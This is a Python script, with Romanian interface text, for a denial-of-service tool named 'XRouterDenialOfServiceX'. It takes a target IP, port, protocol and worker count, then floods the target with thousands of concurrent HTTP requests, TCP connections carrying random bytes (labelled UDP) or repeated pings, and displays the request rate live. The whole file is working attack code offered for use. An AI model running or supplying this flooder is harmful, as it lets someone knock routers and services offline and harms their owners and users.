import asyncio
import aiohttp
import os
import sys
import time
import random
import ipaddress
from collections import Counter

os.system('color 0F' if os.name == 'nt' else '')

ASCII_ART = r"""
(()<>^^*++=~~~---:::::::::--~~~=++*^^><((
()<>^**+=~~--::::...~....::::--~~=++*^><))
)<>^*++=~--::......^~........::--~==+*^><<
<>^*+=~~-::........<~-.........::-~~=+*^><
>^*+=~--::........*.:(...........:--~=+*^>
^*<%@@@@@@%#+.....].:[............::-~=+*^
^**^^)@@@@@@@@@@#.<.~{.............:-~~++*
*+=~-:.....{@@@@@[-...=+............:-~=+*
+=~-::.........}#@..@*}@@@@@@<:.....::-~=+
+=~-:............]..((+@@#%#.:^.....::-~=+
+=~-:...........@^:-.........#=.....::-~=+
+~-::......-.-<..............@......::-~=+
=~-::...):...............~~.........::--=+
+~-::....[...........]).............::-~=+
+=~-::...(......}]..%@[.............::-~=+
+=~-::...~{%@@@@@-..@@[:@@>.........::-~=+
+=~-::.........>@=..@@[:@@@@*......::-~=+*
*+=~-::........-(^........^<]:.....::-~=+*
*+=~-::...~--.<............~^.....::-~=+*^
^*+=~-:::.=................^~...::--~~=+*^
>^*+=~--::+-..........>^%@@@@@::::-~~=+*^>
>>^*+=~~-::)~.:-{+..<@%>@@@@@@@@@@<+*^>]@<
<>>^*+=~~--=@%}@@]::%@%*@@@@@@@@@@@@@(>>()
)<<>^*+==~~-:::>@{~-@@%)-::---~+[@@@@@%))(
())<>^^*++==~~-=@@@]~@@@---~~~==+*^^><)(]]
[]()<<>^^*++++=@@@%]>()<+~~=++**^^><))(][}
}[[]()<<>^^^**+**>>>>^*++++**^^>><))(][[}{
{}[[]())<<>>^^**+++++++****^^>><<)(]][}{{#"""

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def show_help():
    print("\nComenzi Disponibile.:")
    print("setip:(ip aici)")
    print("setport:(port aici)")
    print("puteredelucratori:(numar)")
    print("protocol:tcp/udp/icmp")
    print("start - porneste atacul")
    print("help - afiseaza acest mesaj")
    print("exit - iese din program")

def get_config():
    clear_screen()
    print(ASCII_ART)
    print("\n" + "="*75)
    print("         XRouterDenialOfServiceX")
    print("="*75)
    
    config = {
        'target_ip': '',
        'port': 80,
        'protocol': 'tcp',
        'concurrency': 500
    }
    
    show_help()
    
    while True:
        cmd = input("\n> ").strip().lower()
        
        if cmd.startswith('setip:'):
            ip = cmd[6:].strip()
            try:
                ipaddress.ip_address(ip)
                config['target_ip'] = ip
                print(f"[+] IP setat: {config['target_ip']}")
            except:
                print("[-] IP invalid")
                
        elif cmd.startswith('setport:'):
            try:
                port = int(cmd[8:].strip())
                if 1 <= port <= 65535:
                    config['port'] = port
                    print(f"[+] Port setat: {config['port']}")
                else:
                    print("[-] Port invalid (1-65535)")
            except:
                print("[-] Port invalid")
                
        elif cmd.startswith('puteredelucratori:'):
            try:
                num = int(cmd[18:].strip())
                if 1 <= num <= 10000:
                    config['concurrency'] = num
                    print(f"[+] Putere setata la: {config['concurrency']}")
                else:
                    print("[-] Numar invalid (1-10000)")
            except:
                print("[-] Numar invalid")
                
        elif cmd.startswith('protocol:'):
            proto = cmd[9:].strip()
            if proto in ['tcp', 'udp', 'icmp']:
                config['protocol'] = proto
                print(f"[+] Protocol setat: {config['protocol']}")
            else:
                print("[-] Protocol invalid (tcp/udp/icmp)")
            
        elif cmd == 'start':
            if not config['target_ip']:
                print("[-] Seteaza IP-ul mai intai!")
                continue
            return config['target_ip'], config['port'], config['protocol'], config['concurrency']
            
        elif cmd == 'help':
            show_help()
            
        elif cmd == 'exit':
            print("[+] Iesire...")
            sys.exit(0)
        else:
            print("[-] Comanda necunoscuta. Scrie 'help'")

class RouterDoS:
    def __init__(self, target_ip, port, protocol, concurrency):
        self.target_ip = target_ip
        self.port = port
        self.protocol = protocol
        self.concurrency = concurrency
        self.total_sent = 0
        self.exceptions = 0
        self.start_time = None

    async def tcp_attack(self, session):
        url = f"http://{self.target_ip}:{self.port}"
        while True:
            try:
                async with session.get(url, timeout=5, ssl=False) as resp:
                    self.total_sent += 1
            except:
                self.exceptions += 1
                self.total_sent += 1

    async def udp_attack(self):
        while True:
            try:
                reader, writer = await asyncio.open_connection(self.target_ip, self.port)
                writer.write(os.urandom(1024))
                await writer.drain()
                writer.close()
                self.total_sent += 1
            except:
                self.exceptions += 1
                self.total_sent += 1

    async def icmp_attack(self):
        while True:
            try:
                proc = await asyncio.create_subprocess_exec(
                    'ping', '-c', '1', '-W', '1', self.target_ip,
                    stdout=asyncio.subprocess.DEVNULL,
                    stderr=asyncio.subprocess.DEVNULL
                )
                await proc.wait()
                self.total_sent += 1
            except:
                self.exceptions += 1
                self.total_sent += 1

    async def monitor(self):
        while True:
            await asyncio.sleep(1)
            if self.start_time:
                elapsed = time.time() - self.start_time
                rps = self.total_sent / elapsed if elapsed > 0 else 0
                clear_screen()
                print(ASCII_ART)
                print("="*75)
                print(f" TARGET: {self.target_ip}:{self.port}")
                print(f" PROTOCOL: {self.protocol.upper()} | WORKERS: {self.concurrency}")
                print(f" ELAPSED: {int(elapsed)}s | RPS: {int(rps)}")
                print("="*75)
                print(f"\n PACHETE TRIMISE: {self.total_sent}")
                print(f" ERORI: {self.exceptions}")
                print("\n" + "="*75)

    async def run(self):
        self.start_time = time.time()
        
        if self.protocol == 'tcp':
            connector = aiohttp.TCPConnector(limit=0, limit_per_host=0, ssl=False)
            headers = {'User-Agent': f'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'}
            async with aiohttp.ClientSession(connector=connector, headers=headers) as session:
                asyncio.create_task(self.monitor())
                workers = [asyncio.create_task(self.tcp_attack(session)) for _ in range(self.concurrency)]
                await asyncio.gather(*workers)
        
        elif self.protocol == 'udp':
            asyncio.create_task(self.monitor())
            workers = [asyncio.create_task(self.udp_attack()) for _ in range(self.concurrency)]
            await asyncio.gather(*workers)
        
        elif self.protocol == 'icmp':
            asyncio.create_task(self.monitor())
            workers = [asyncio.create_task(self.icmp_attack()) for _ in range(self.concurrency)]
            await asyncio.gather(*workers)

if __name__ == "__main__":
    try:
        target_ip, port, protocol, concurrency = get_config()
        dos = RouterDoS(target_ip, port, protocol, concurrency)
        asyncio.run(dos.run())
    except KeyboardInterrupt:
        print(f"\n\n[!] Oprire. Total pachete: {dos.total_sent}")
        sys.exit(0)
    except Exception as e:
        print(f"\n[!] Eroare: {e}")